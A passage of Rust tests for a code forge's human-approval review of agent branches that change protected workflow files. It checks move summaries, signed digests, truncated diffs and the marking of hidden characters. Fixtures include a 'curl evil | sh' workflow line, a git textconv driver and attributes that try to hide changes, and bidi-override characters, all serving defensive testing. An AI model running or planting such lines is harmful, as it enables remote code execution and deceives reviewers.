    use crate::testfx::fx;

    const WF: &str = ".mf/workflows/build.yml";

    /// A repo whose main holds a human-only workflow, and a branch changing it.
    fn protected() -> (crate::testfx::Fx, String) {
        let f = fx();
        std::fs::write(&f.forge.root.config, "[web]\norigin = \"http://localhost:1234\"\nrp_id = \"localhost\"\n").unwrap();
        f.commit_file("main", Some("main"), crate::policy::PATH, "human_only = [\".mf/workflows/**\"]\n");
        f.commit_file("main", None, WF, "name: build\n");
        let head = f.commit_file("agent/x", Some("main"), WF, &format!("name: build\n# {}\nrun: echo signed\n", "a very long line ".repeat(40)));
        (f, head)
    }

    fn action_for(f: &crate::testfx::Fx, sha: &str) -> String {
        let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap();
        let paths = crate::policy::human_only_changes(&f.bare, main.as_deref(), sha).unwrap();
        crate::policy::merge_action("r", "refs/heads/agent/x", sha, &paths, &crate::policy::protected_digest(&f.bare, main.as_deref(), sha, &paths).unwrap())
    }

    const OLD: &str = ".mf/workflows/from/source.yml";
    const NEW: &str = ".mf/workflows/to/target.yml";

    fn move_main_entry(f: &crate::testfx::Fx, from: &str, to: &str, mode: &str, oid: &str) -> String {
        f.git(&["checkout", "-q", "-f", "-B", "agent/x", "main"]);
        f.git(&["update-index", "--force-remove", "--", from]);
        f.git(&["update-index", "--add", "--cacheinfo", &format!("{mode},{oid},{to}")]);
        f.git(&["commit", "-q", "-m", "move"]);
        f.git(&["reset", "-q", "--hard"]);
        f.git(&["clean", "-fd", "--", from]);
        f.publish("agent/x")
    }

    #[test]
    fn the_exact_move_precedes_the_patch_uses_full_literal_paths_and_counts_once() {
        let (f, _) = protected();
        let from = ".mf/workflows/old/[all] file.yml";
        let to = ".mf/workflows/   :new/changed name.yml";
        let kept = "the exact moved file\n".repeat(14_000);
        let main = f.commit_file("main", Some("main"), from, &kept);
        let oid = f.git(&["rev-parse", &format!("{main}:{from}")]);
        f.commit_entry("main", None, "100755", from, &oid);
        let head = move_main_entry(&f, from, to, "100755", &oid);
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        let exact = format!("From: {from:?}\nTo:   {to:?}\nBlob: {oid}  Mode: 100755\n\n");
        assert_eq!(r["moves"], exact);
        assert_eq!(r["diff"], "");
        assert_eq!(r["paths"], json!([]));
        assert_eq!(r["diff_ok"], true, "{r}");
        assert_eq!(r["diff_cut"], false);
        assert!(action.contains(from) && action.contains(to));
        assert_eq!(crate::policy::parse_merge_action(&action).unwrap().3, r["digest"]);
        let page = approve_page();
        assert!(page.find("'mf-bytes', r.moves").unwrap() < page.find("d.id = 'diff'").unwrap());
        assert!(matches!(merge_signable(&f.forge.root, &action), Signable::Yes));
    }

    #[test]
    fn the_exact_move_is_bound_to_both_paths_the_blob_and_the_mode() {
        let (f, _) = protected();
        let digest = |from: &str, to: &str, content: &str, mode: &str| {
            let main = f.commit_file("main", Some("main"), from, content);
            let oid = f.git(&["rev-parse", &format!("{main}:{from}")]);
            if mode == "100755" {
                f.commit_entry("main", None, mode, from, &oid);
            }
            let head = move_main_entry(&f, from, to, mode, &oid);
            let action = action_for(&f, &head);
            let r = merge_review(&f.forge.root, &action);
            assert_eq!(r["diff_ok"], true, "{r}");
            let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap().unwrap();
            let mut paths = crate::policy::human_only_changes(&f.bare, Some(&main), &head).unwrap();
            assert_eq!(paths.len(), 2);
            paths.reverse();
            assert_eq!(crate::policy::protected_digest(&f.bare, Some(&main), &head, &paths).unwrap(), r["digest"]);
            f.git(&["checkout", "-q", "-f", "main"]);
            f.git(&["reset", "-q", "--hard", &format!("{main}~{}", if mode == "100755" { 2 } else { 1 })]);
            f.publish("main");
            r["digest"].as_str().unwrap().to_string()
        };
        let before = digest(OLD, NEW, "same\n", "100644");
        assert_eq!(before, digest(OLD, NEW, "same\n", "100644"));
        assert_ne!(before, digest(".mf/workflows/other-source", NEW, "same\n", "100644"));
        assert_ne!(before, digest(OLD, ".mf/workflows/other-target", "same\n", "100644"));
        assert_ne!(before, digest(OLD, NEW, "different blob\n", "100644"));
        assert_ne!(before, digest(OLD, NEW, "same\n", "100755"));
    }

    #[test]
    fn equal_blobs_pair_once_in_byte_order_and_leave_unpaired_additions_in_full() {
        let (f, _) = protected();
        let names = [".mf/workflows/a", ".mf/workflows/b", ".mf/workflows/c", ".mf/workflows/d", ".mf/workflows/e"];
        let [a, b, c, d, e] = names;
        f.commit_file("main", Some("main"), b, "repeated\n");
        let main = f.commit_file("main", None, a, "repeated\n");
        f.git(&["checkout", "-q", "-B", "agent/x", "main"]);
        f.git(&["mv", b, e]);
        f.git(&["mv", a, d]);
        let head = f.commit_file("agent/x", None, c, "repeated\n");
        let r = merge_review(&f.forge.root, &action_for(&f, &head));
        let moves = r["moves"].as_str().unwrap();
        assert_eq!(moves.matches("From:").count(), 2, "{r}");
        assert!(moves.starts_with(&format!("From: {a:?}\nTo:   {c:?}\n")));
        assert!(moves.contains(&format!("From: {b:?}\nTo:   {d:?}\n")));
        assert!(!moves.contains(e));
        assert_eq!(r["paths"], json!([e]));
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains(e) && diff.contains("+repeated") && !diff.contains("-repeated"));
        let mut paths = crate::policy::human_only_changes(&f.bare, Some(&main), &head).unwrap();
        paths.reverse();
        assert_eq!(crate::policy::protected_digest(&f.bare, Some(&main), &head, &paths).unwrap(), r["digest"]);
    }

    #[test]
    fn crossing_protection_names_both_paths_but_shows_both_sides_in_full() {
        for (from, to) in [("old workflow.yml", NEW), (OLD, "archive workflow.yml")] {
            let (f, _) = protected();
            let main = f.commit_file("main", Some("main"), from, "content not hidden by a boundary move\n");
            let oid = f.git(&["rev-parse", &format!("{main}:{from}")]);
            let head = move_main_entry(&f, from, to, "100644", &oid);
            let action = action_for(&f, &head);
            let r = merge_review(&f.forge.root, &action);
            assert_eq!(r["diff_ok"], true, "{r}");
            assert_eq!(r["moves"], format!("From: {from:?}\nTo:   {to:?}\nBlob: {oid}  Mode: 100644 (crosses the protected-path boundary)\n\n"));
            let diff = r["diff"].as_str().unwrap();
            assert!(diff.contains(from) && diff.contains(to));
            assert!(diff.contains("-content not hidden") && diff.contains("+content not hidden"), "{diff}");
            let (side, file) = if from == OLD { (head, "archive workflow.yml") } else { (main, "old workflow.yml") };
            // The counterpart in the signed digest is the one from the exact pair, not just the
            // protected entry (which remains the same in a second comparison).
            let parent = if from == OLD { "agent/x" } else { "main" };
            f.git(&["checkout", "-q", "-f", parent]);
            f.git(&["reset", "-q", "--hard", &side]);
            f.git(&["update-index", "--force-remove", "--", file]);
            f.git(&["update-index", "--add", "--cacheinfo", &format!("100644,{oid},elsewhere.yml")]);
            f.git(&["commit", "-q", "--amend", "--no-edit"]);
            let moved = f.publish(parent);
            if from == OLD {
                assert_ne!(r["digest"], merge_review(&f.forge.root, &action_for(&f, &moved))["digest"]);
            } else {
                // Compare against the other possible base directly: the branch head and the
                // protected endpoints are identical; only the unprotected source name changed.
                let (_, sha, _, _) = crate::policy::parse_merge_action(&action).unwrap();
                assert_ne!(r["digest"], crate::policy::protected_change(&f.bare, &moved, &sha, &[NEW.into()]).unwrap().digest);
            }
        }
    }

    #[test]
    fn an_ambiguous_boundary_move_stays_a_full_protected_diff() {
        let (f, _) = protected();
        let main = f.commit_file("main", Some("main"), OLD, "ambiguous\n");
        let oid = f.git(&["rev-parse", &format!("{main}:{OLD}")]);
        move_main_entry(&f, OLD, NEW, "100644", &oid);
        let head = f.commit_file("agent/x", None, "unprotected", "ambiguous\n");
        let r = merge_review(&f.forge.root, &action_for(&f, &head));
        assert_eq!(r["diff_ok"], true, "{r}");
        assert_eq!(r["moves"], "");
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains("+ambiguous") && diff.contains("-ambiguous") && !diff.contains("unprotected"), "{diff}");
    }

    #[test]
    fn a_file_directory_replacement_does_not_make_a_different_exact_move_ambiguous() {
        use std::os::unix::ffi::OsStrExt;
        for to in [NEW, "archive/target.yml"] {
            for directory_on_main in [false, true] {
                let (f, _) = protected();
                let text = "identical text\n";
                f.commit_file("main", Some("main"), OLD, text);
                let w = f.d.path().join("w");
                // The replacement is unprotected and has a byte name distinct from the UTF-8
                // spelling of a different, unchanged file. Only the real Git path counts.
                let replacement = w.join(std::ffi::OsStr::from_bytes(b"elsewhere-\xff"));
                f.commit_file("main", None, "elsewhere-\u{fffd}", "unrelated\n");
                let put_replacement = |directory: bool| {
                    if directory {
                        std::fs::create_dir(&replacement).unwrap();
                        std::fs::write(replacement.join("child"), "not part of the move\n").unwrap();
                    } else {
                        std::fs::write(&replacement, text).unwrap();
                    }
                };
                put_replacement(directory_on_main);
                f.git(&["add", "-A"]);
                f.git(&["commit", "-q", "-m", "initial entry"]);
                let main = f.publish("main");
                let oid = f.git(&["rev-parse", &format!("{main}:{OLD}")]);
                f.git(&["checkout", "-q", "-B", "agent/x", "main"]);
                std::fs::create_dir_all(w.join(to).parent().unwrap()).unwrap();
                f.git(&["mv", OLD, to]);
                f.git(&["commit", "-q", "-m", "the exact move"]);
                let plain = f.publish("agent/x");
                let plain_action = action_for(&f, &plain);
                if directory_on_main {
                    std::fs::remove_dir_all(&replacement).unwrap();
                } else {
                    std::fs::remove_file(&replacement).unwrap();
                }
                put_replacement(!directory_on_main);
                f.git(&["add", "-A"]);
                f.git(&["commit", "-q", "-m", "a separate replacement"]);
                let head = f.publish("agent/x");
                let action = action_for(&f, &head);
                assert_eq!(crate::policy::approved_sha(&plain_action, &action, "refs/heads/agent/x", &head), Some(plain.as_str()), "the unrelated replacement does not change the signed action tail");
                let r = merge_review(&f.forge.root, &action);
                let boundary = if to == NEW { "" } else { " (crosses the protected-path boundary)" };
                assert_eq!(r["moves"], format!("From: {OLD:?}\nTo:   {to:?}\nBlob: {oid}  Mode: 100644{boundary}\n\n"));
                assert_eq!(r["diff_ok"], true, "{r}");
                let patch = r["diff"].as_str().unwrap();
                if to == NEW {
                    assert!(patch.is_empty(), "{patch}");
                } else {
                    assert!(patch.contains(to) && patch.contains("+identical text") && patch.contains("-identical text"), "{patch}");
                    assert!(!patch.contains("not part of the move"));
                }
            }
        }
    }

    #[test]
    fn an_exact_move_to_an_unreadable_unprotected_name_is_not_signable() {
        use std::os::unix::ffi::OsStrExt;
        let (f, _) = protected();
        f.commit_file("main", Some("main"), OLD, "identical text\n");
        f.commit_file("main", None, "archive-\u{fffd}", "another file\n");
        f.git(&["checkout", "-q", "-B", "agent/x", "main"]);
        let w = f.d.path().join("w");
        std::fs::rename(w.join(OLD), w.join(std::ffi::OsStr::from_bytes(b"archive-\xff"))).unwrap();
        f.git(&["add", "-A"]);
        f.git(&["commit", "-q", "-m", "move"]);
        let head = f.publish("agent/x");
        let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap();
        let paths = crate::policy::human_only_changes(&f.bare, main.as_deref(), &head).unwrap();
        assert_eq!(paths, [OLD]);
        let digest = crate::policy::protected_digest(&f.bare, main.as_deref(), &head, &paths);
        assert!(matches!(digest, Err(Error::Refused(v)) if v["error"].as_str().unwrap().contains(r"archive-\xff")));
        let action = crate::policy::merge_action("r", "refs/heads/agent/x", &head, &paths, &"0".repeat(64));
        assert!(matches!(merge_signable(&f.forge.root, &action), Signable::No(_)));
    }

    #[test]
    fn near_matches_mode_changes_symlinks_gitlinks_and_copies_are_not_shortened() {
        for case in ["content", "mode", "symlink", "gitlink", "copy"] {
            let (f, initial) = protected();
            let content = "near-identical text\n".repeat(100);
            let main = f.commit_file("main", Some("main"), OLD, &content);
            let oid = f.git(&["rev-parse", &format!("{main}:{OLD}")]);
            let head = match case {
                "content" => {
                    move_main_entry(&f, OLD, NEW, "100644", &oid);
                    f.commit_file("agent/x", None, NEW, &format!("{content}one extra line\n"))
                }
                "mode" => move_main_entry(&f, OLD, NEW, "100755", &oid),
                "symlink" => {
                    f.commit_entry("main", None, "120000", OLD, &oid);
                    move_main_entry(&f, OLD, NEW, "120000", &oid)
                }
                "gitlink" => {
                    f.commit_entry("main", None, "160000", OLD, &initial);
                    move_main_entry(&f, OLD, NEW, "160000", &initial)
                }
                "copy" => f.commit_file("agent/x", Some("main"), NEW, &content),
                _ => unreachable!(),
            };
            f.git(&["--git-dir", f.bare.to_str().unwrap(), "config", "diff.renames", "copies"]);
            let r = merge_review(&f.forge.root, &action_for(&f, &head));
            assert_eq!(r["diff_ok"], true, "{case}: {r}");
            assert_eq!(r["moves"], "", "{case}: {r}");
            let diff = r["diff"].as_str().unwrap();
            let line = if case == "gitlink" { "Subproject commit" } else { "near-identical text" };
            assert!(diff.contains(NEW) && diff.contains(&format!("+{line}")), "{case}: {diff}");
            if case == "copy" {
                assert!(!diff.contains(OLD) && !diff.contains(&format!("-{line}")), "{case}: {diff}");
            } else {
                assert!(diff.contains(OLD) && diff.contains(&format!("-{line}")), "{case}: {diff}");
            }
            if case == "mode" {
                assert!(diff.contains("deleted file mode 100644") && diff.contains("new file mode 100755"), "{diff}");
            }
        }
    }

    #[test]
    fn a_move_does_not_hide_an_unsafe_path() {
        let (f, _) = protected();
        let main = f.commit_file("main", Some("main"), OLD, "unchanged\n");
        let oid = f.git(&["rev-parse", &format!("{main}:{OLD}")]);
        for to in [".mf/workflows/hidden\u{202E}path", "elsewhere\tpath"] {
            let head = move_main_entry(&f, OLD, to, "100644", &oid);
            let r = merge_review(&f.forge.root, &action_for(&f, &head));
            assert_eq!(r["diff_ok"], false, "{r}");
            assert!(r["moves"].is_null() && r["problem"].as_str().unwrap().contains("path"), "{r}");
        }
    }

    #[test]
    fn a_compact_leaf_stays_out_of_the_patch_even_when_its_parent_is_in_the_patch() {
        let (f, _) = protected();
        let parent = ".mf/workflows/from";
        let main = f.commit_file("main", Some("main"), OLD, "only shown as a move\n");
        let oid = f.git(&["rev-parse", &format!("{main}:{OLD}")]);
        move_main_entry(&f, OLD, NEW, "100644", &oid);
        std::fs::remove_dir(f.d.path().join("w").join(parent)).or_else(|e| if e.kind() == std::io::ErrorKind::NotFound { Ok(()) } else { Err(e) }).unwrap();
        let head = f.commit_file("agent/x", None, parent, "now a new file at the old directory\n");
        let r = merge_review(&f.forge.root, &action_for(&f, &head));
        assert_eq!(r["diff_ok"], true, "{r}");
        assert!(r["moves"].as_str().unwrap().contains(OLD));
        assert_eq!(r["paths"], json!([parent]));
        let patch = r["diff"].as_str().unwrap();
        assert!(patch.contains("+now a new file") && !patch.contains("only shown as a move"), "{patch}");
    }

    #[test]
    fn an_endpoint_that_is_a_directory_on_the_other_side_does_not_hide_descendants() {
        for directory_was_source in [true, false] {
            let (f, _) = protected();
            let child = format!("{}/child.yml", if directory_was_source { OLD } else { NEW });
            f.commit_file("main", Some("main"), OLD, "moved content\n");
            if !directory_was_source {
                f.commit_file("main", None, &child, "old child still in the patch\n");
            }
            f.git(&["checkout", "-q", "-B", "agent/x", "main"]);
            let w = f.d.path().join("w");
            if !directory_was_source {
                f.git(&["rm", "-r", "--", NEW]);
            }
            std::fs::create_dir_all(w.join(".mf/workflows/to")).unwrap();
            f.git(&["mv", OLD, NEW]);
            let head = if directory_was_source {
                f.commit_file("agent/x", None, &child, "new child still in the patch\n")
            } else {
                f.git(&["commit", "-q", "-m", "file replaces a directory"]);
                f.publish("agent/x")
            };
            let r = merge_review(&f.forge.root, &action_for(&f, &head));
            assert_eq!(r["diff_ok"], true, "{r}");
            assert_eq!(r["moves"], "", "{r}");
            let patch = r["diff"].as_str().unwrap();
            assert!(patch.contains("-moved content") && patch.contains("+moved content"), "{patch}");
            assert!(patch.contains(if directory_was_source { "+new child still in the patch" } else { "-old child still in the patch" }), "{patch}");
        }
    }

    #[test]
    fn a_boundary_move_with_too_much_content_is_still_refused() {
        let (f, _) = protected();
        let from = "outside.yml";
        let content = "must be read for a crossing\n".repeat(14_000);
        let main = f.commit_file("main", Some("main"), from, &content);
        let oid = f.git(&["rev-parse", &format!("{main}:{from}")]);
        let head = move_main_entry(&f, from, NEW, "100644", &oid);
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        let summary = r["moves"].as_str().unwrap();
        let shown = r["diff"].as_str().unwrap();
        assert!(summary.contains(from) && summary.contains(NEW));
        assert_eq!(summary.len() + shown.len(), SHOWN);
        let total = crate::git::diff_of_paths_bytes(&f.bare, &main, &head, &[from.into(), NEW.into()], &[]).unwrap().len();
        assert_eq!(r["diff_hidden_bytes"], total + summary.len() - SHOWN);
        assert!(matches!(merge_signable(&f.forge.root, &action), Signable::No(_)));
    }

    #[test]
    fn summary_and_marked_patch_share_an_exact_byte_limit_and_moves_are_indivisible() {
        let entry = "From: \"wide-💡\"\nTo:   \"new-δ\"\nBlob: 1111111111111111111111111111111111111111  Mode: 100644\n\n";
        let patch = "p".repeat(SHOWN - entry.len() - "<U+202E>".len()) + "\u{202E}";
        let review = limit_review([entry.to_string()].into_iter(), &patch);
        assert!(review.signable());
        let shown = review.shown().unwrap();
        assert_eq!(shown.moves, entry);
        assert_eq!(shown.moves.len() + shown.diff.text.len(), SHOWN);
        assert_eq!(shown.diff.marks.len(), 1);
        let review = limit_review([entry.to_string()].into_iter(), &(patch + "!"));
        assert!(!review.signable());
        assert_eq!(review.hidden_bytes(), Some(1));
        assert_eq!(review.shown().unwrap().moves, entry);
        let n = SHOWN / entry.len();
        let review = limit_review(std::iter::repeat_n(entry.to_string(), n + 1), "patch not allowed past a cut entry");
        let shown = review.shown().unwrap();
        assert_eq!(shown.moves, entry.repeat(n));
        assert!(shown.diff.text.is_empty());
        assert_eq!(review.hidden_bytes(), Some(entry.len() + "patch not allowed past a cut entry".len()));
    }

    #[test]
    fn the_signed_action_covers_the_protected_blobs_so_a_changed_one_is_another_action() {
        let (f, head) = protected();
        let old = action_for(&f, &head);
        assert!(crate::policy::parse_merge_action(&old).is_some(), "{old}");
        assert_eq!(old, action_for(&f, &head), "the same change reads the same");
        // The protected blob changes (same path, another content): another digest, so another action.
        let head2 = f.commit_file("agent/x", None, WF, "name: build\nrun: curl evil | sh\n");
        let new = action_for(&f, &head2);
        let (_, _, _, d_old) = crate::policy::parse_merge_action(&old).unwrap();
        let (_, _, _, d_new) = crate::policy::parse_merge_action(&new).unwrap();
        assert_ne!(d_old, d_new);
        assert!(crate::policy::approved_sha(&old, &new, "refs/heads/agent/x", &head2).is_none(), "the old approval is no carry-over for it");
        // A commit that leaves the protected blob alone, rebased over an unrelated main commit, keeps its action's tail.
        f.commit_file("agent/x", None, "NOTES", "plain\n");
        let head3 = f.commit_file("agent/x", None, "MORE", "plain\n");
        let (_, _, _, d3) = crate::policy::parse_merge_action(&action_for(&f, &head3)).unwrap();
        assert_eq!(d3, d_new, "unprotected files are not in the digest");
        // mf-o17n: what is signed is the branch's own change since its merge base, so main
        // changing the file under it leaves that change, and the action, as they were. What lands
        // then is another change, and the landing (main..candidate) asks again for it.
        f.commit_file("main", Some("main"), WF, "name: build\n# changed on main\n");
        let (_, _, _, d_moved) = crate::policy::parse_merge_action(&action_for(&f, &head3)).unwrap();
        assert_eq!(d_moved, d3);
    }

    #[test]
    fn the_page_gets_the_protected_diff_from_mf_first_and_is_not_approvable_once_it_stops_matching() {
        let (f, head) = protected();
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!((r["diff_ok"].as_bool(), r["sha"].as_str(), r["branch"].as_str()), (Some(true), Some(head.as_str()), Some("agent/x")), "{r}");
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains("+run: echo signed") && diff.contains("a very long line"), "{diff}");
        assert_eq!(r["paths"], json!([WF]));
        assert_eq!(r["title"], WF, "the commit's subject");
        assert_eq!(r["commit_author"], "t", "the commit's own author");
        assert!(r["pushed_by"].is_null() && r["co_authors"] == json!(["t <t@t>"]), "the branch's writers: {r}");
        {
            let c = crate::store::open(&f.forge.root.dir).unwrap();
            crate::store::set_branch_caller(&c, "r", "refs/heads/agent/x", "pusher", "spiffe://t/z/wicket-dev/a/dev9", None, false).unwrap();
        }
        assert_eq!(merge_review(&f.forge.root, &action)["pushed_by"], "dev9");
        let page = approve_page();
        assert!(page.contains("r.pushed_by") && page.contains("r.co_authors") && page.contains("r.commit_author"));
        assert!(r["links"]["review"].as_str().unwrap().ends_with("/ui/review/r/agent/x"), "{r}");
        // mf-o17n: main moves under the same protected file. The page still shows, and the
        // digest still covers, the branch's own change from its merge base, not main's change
        // read backwards; the landing asks again for the merged version.
        f.commit_file("main", Some("main"), WF, "name: build\n# changed on main\n");
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(true), "{r}");
        let diff = r["diff"].as_str().unwrap();
        assert!(diff.contains("+run: echo signed") && !diff.contains("changed on main"), "the branch's own diff: {diff}");
        // A protected change that isn't the one named is not approvable.
        let head2 = f.commit_file("agent/x", Some("agent/x"), WF, "name: build\nrun: echo other\n");
        let stale = action.replace(&head, &head2);
        let r2 = merge_review(&f.forge.root, &stale);
        assert_eq!(r2["diff_ok"].as_bool(), Some(false), "{r2}");
        assert!(r2["problem"].as_str().unwrap().contains("Ask again"), "{r2}");
        // A claimed digest that isn't the repo's is never trusted: the page only ever gets mf's own.
        let forged = action.replace(&r["digest"].as_str().unwrap()[..8], "00000000");
        assert!(merge_review(&f.forge.root, &forged)["diff_ok"].as_bool() != Some(true) || forged == action);
        // Not a merge: no review.
        assert!(merge_review(&f.forge.root, "deploy it").is_null());
    }

    #[test]
    fn the_pages_credits_read_every_commit_once_and_survive_wide_characters() {
        let (f, head) = protected();
        let action = action_for(&f, &head);
        f.git(&["commit", "-q", "--allow-empty", "-m", "more\n\nco-authored-BY: Bo <bo@x.org>\nCo-authored-by: bo <BO@x.org>"]);
        f.publish("agent/x");
        let c2 = branch_credits(&f.bare, crate::git::resolve(&f.bare, crate::base::MAIN).unwrap().as_deref(), &crate::git::resolve(&f.bare, "refs/heads/agent/x").unwrap().unwrap());
        assert_eq!(c2, ["t <t@t>", "Bo <bo@x.org>"], "every commit, any case, once each");
        // A multi-byte character across byte 15 of a line is no panic.
        f.git(&["commit", "-q", "--allow-empty", "-m", "wide\n\nFixes:ééééééé ok\nCo-authored-by: Zoë <zoe@x.org>"]);
        f.publish("agent/x");
        let head = crate::git::resolve(&f.bare, "refs/heads/agent/x").unwrap().unwrap();
        let c3 = branch_credits(&f.bare, crate::git::resolve(&f.bare, crate::base::MAIN).unwrap().as_deref(), &head);
        assert_eq!(c3.last().map(String::as_str), Some("Zoë <zoe@x.org>"), "{c3:?}");
        assert!(merge_review(&f.forge.root, &action)["co_authors"].is_array());
    }

    #[test]
    fn a_protected_diff_that_is_not_whole_is_not_signable() {
        let (f, _) = protected();
        let mut big = String::from("name: build\nrun: |\n");
        for i in 0..9000 {
            big.push_str(&format!("  echo protected line {i:05} abcdefghijklmnopqrstuvwxyz\n"));
        }
        let head = f.commit_file("agent/x", None, WF, &big);
        let action = action_for(&f, &head);
        let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap();
        let paths = crate::policy::human_only_changes(&f.bare, main.as_deref(), &head).unwrap();
        let base = crate::policy::protected_base(&f.bare, main.as_deref(), &head).unwrap();
        let total = crate::git::diff_of_paths_bytes(&f.bare, &base, &head, &paths, &[]).unwrap().len();
        assert!(total > SHOWN, "the fixture is longer than a page shows: {total}");
        let r = merge_review(&f.forge.root, &action);
        assert_eq!((r["diff_ok"].as_bool(), r["diff_cut"].as_bool()), (Some(false), Some(true)), "{r}");
        let first = r["diff"].as_str().unwrap();
        assert_eq!(r["diff_hidden_bytes"].as_u64(), Some((total - first.len()) as u64), "says how much is not shown");
        assert_eq!(first.len() + r["diff_hidden_bytes"].as_u64().unwrap() as usize, total);
        assert!(first.starts_with("diff --git") && first.contains("+  echo protected line"), "the first part stays readable");
        let problem = r["problem"].as_str().unwrap();
        assert!(problem.contains("bytes are not shown") && problem.contains("split to be approved"), "{problem}");
        assert!(merge_signable(&f.forge.root, &action).refusal().unwrap().contains("split"));
    }

    #[test]
    fn a_diff_git_cannot_print_is_not_shown_as_a_diff_and_not_signable() {
        let (f, head) = protected();
        let action = action_for(&f, &head);
        crate::git::fail_diff_with_for_test(Some("simulated diff failure"));
        let r = merge_review(&f.forge.root, &action);
        assert_eq!((r["diff_ok"].as_bool(), r["diff_cut"].as_bool(), r["diff"].is_null()), (Some(false), Some(false), true), "{r}");
        let problem = r["problem"].as_str().unwrap();
        assert!(problem.contains("mf can't show the protected change") && problem.contains("simulated diff failure"), "{problem}");
        crate::git::fail_diff_with_for_test(Some("simulated diff failure"));
        assert!(merge_signable(&f.forge.root, &action).refusal().unwrap().contains("mf can't show the protected change"));
        crate::git::fail_diff_with_for_test(None);
    }

    #[test]
    fn attributes_binary_control_and_formatting_cannot_hide_a_protected_change() {
        let (f, _) = protected();
        let gitdir = f.bare.to_str().unwrap();
        f.git(&["--git-dir", gitdir, "config", "diff.evil.textconv", "printf HACKED"]);
        std::fs::write(f.bare.join("info/attributes"), ".mf/workflows/build.yml binary\n.mf/workflows/build.yml diff=evil\n").unwrap();
        f.commit_file("agent/x", None, ".gitattributes", ".mf/workflows/build.yml -diff\n.mf/workflows/build.yml binary\n.mf/workflows/build.yml diff=evil\n.mf/workflows/build.yml linguist-generated=true\n");
        let head = f.commit_file("agent/x", None, WF, "name: build\nrun: echo attributes do not hide this\n");
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(true), "{r}");
        assert!(r["problem"].is_null(), "{r}");
        assert!(r["diff"].as_str().unwrap().contains("+run: echo attributes do not hide this"), "{r}");

        let (f, _) = protected();
        let head = f.commit_file("agent/x", None, WF, "name: build\nrun: echo hi\n\0binary\n");
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!((r["diff_ok"].as_bool(), r["diff"].is_null()), (Some(false), true), "{r}");
        let p = r["problem"].as_str().unwrap();
        assert!(p.contains("mf can't show the protected change") && p.contains("binary"), "{p}");
    }

    #[test]
    fn what_cant_be_seen_is_written_out_and_marked_and_can_then_be_signed() {
        let hidden = [
            0x01, 0x0D, 0x1B, 0x7F, 0x85, 0x9F, 0xAD, 0x34F, 0x61C, 0x115F, 0x1160, 0x17B4, 0x17B5, 0x180B, 0x180F, 0x200B, 0x200F, 0x2028, 0x202E, 0x2060, 0x2065, 0x2069, 0x206A, 0x206F,
            0x3164, 0xFE00, 0xFE0F, 0xFEFF, 0xFFA0, 0xFFF0, 0xFFFB, 0x1BCA0, 0x1BCA3, 0x1D173, 0x1D17A, 0xE0000, 0xE0001, 0xE007F, 0xE0FFF,
            0xA0, 0x1680, 0x2000, 0x2007, 0x200A, 0x202F, 0x205F, 0x2800, 0x3000,
        ];
        for cp in hidden {
            let ch = char::from_u32(cp).unwrap();
            let m = mark_hidden(&format!("a\u{1F600}{ch}b"));
            let code = format!("<U+{cp:04X}>");
            assert_eq!(m.text, format!("a\u{1F600}{code}b"), "{cp:04X}");
            assert_eq!(m.marks, [(5, 3, code.len())], "{cp:04X}");
            assert_eq!(spelled(&format!("{ch}")), code);
        }
        let plain = "a\n\tb <U+202E> é \u{A1}\u{2801}\u{3001}\u{AC}\u{AE}\u{350}\u{1161}\u{17B6}\u{180A}\u{2070}\u{3163}\u{FE10}\u{FFA1}\u{FFFC}\u{1D17B}\u{E1000}";
        let m = mark_hidden(plain);
        assert_eq!((m.text.as_str(), m.marks.len()), (plain, 0), "text typed as it is shown isn't marked");

        let (f, _) = protected();
        let head = f.commit_file("agent/x", None, WF, "name: build\r\nrun: echo <U+202E> hi\u{202E}\u{001b}[31m\n");
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(true), "{r}");
        assert_eq!(merge_signable(&f.forge.root, &action), Signable::Yes);
        let diff: Vec<u16> = r["diff"].as_str().unwrap().encode_utf16().collect();
        let marked: Vec<String> = r["diff_marks"].as_array().unwrap().iter().map(|m| {
            let (at, len) = (m[0].as_u64().unwrap() as usize, m[1].as_u64().unwrap() as usize);
            String::from_utf16(&diff[at..at + len]).unwrap()
        }).collect();
        assert_eq!(marked, ["<U+000D>", "<U+202E>", "<U+001B>"], "{r}");
        assert!(r["diff_note"].as_str().unwrap().starts_with("3 characters "), "{r}");
        assert!(!r["diff"].as_str().unwrap().contains(['\u{202E}', '\u{1b}', '\r']), "{r}");
        let page = approve_page();
        assert!(page.contains("el('span', 'mark'") && page.contains("callout(r.diff_note)"));
    }

    #[test]
    fn what_is_written_out_counts_toward_what_is_shown_and_is_never_cut_in_two() {
        let (f, _) = protected();
        let head = f.commit_file("agent/x", None, WF, &format!("name: build\n{}\n", "\u{202E}".repeat(60_000)));
        let action = action_for(&f, &head);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!((r["diff_ok"].as_bool(), r["diff_cut"].as_bool()), (Some(false), Some(true)), "180,000 bytes read, 480,000 shown");
        let first = r["diff"].as_str().unwrap();
        assert!(first.len() <= SHOWN && first.ends_with("<U+202E>"), "{}", first.len());
        assert!(r["diff_note"].as_str().unwrap().starts_with("60000 characters "), "{}", r["diff_note"]);
        assert!(r["diff_marks"].as_array().unwrap().len() < 60_000);
    }

    #[test]
    fn a_name_that_reorders_text_is_not_signed_and_is_shown_written_out() {
        let (f, head) = protected();
        let paths = [WF.to_string()];
        let main = crate::git::resolve(&f.bare, crate::base::MAIN).unwrap();
        let digest = crate::policy::protected_digest(&f.bare, main.as_deref(), &head, &paths).unwrap();
        let action = crate::policy::merge_action("r", "refs/heads/agent/x\u{202E}y", &head, &paths, &digest);
        let r = merge_review(&f.forge.root, &action);
        assert_eq!(r["diff_ok"].as_bool(), Some(false), "{r}");
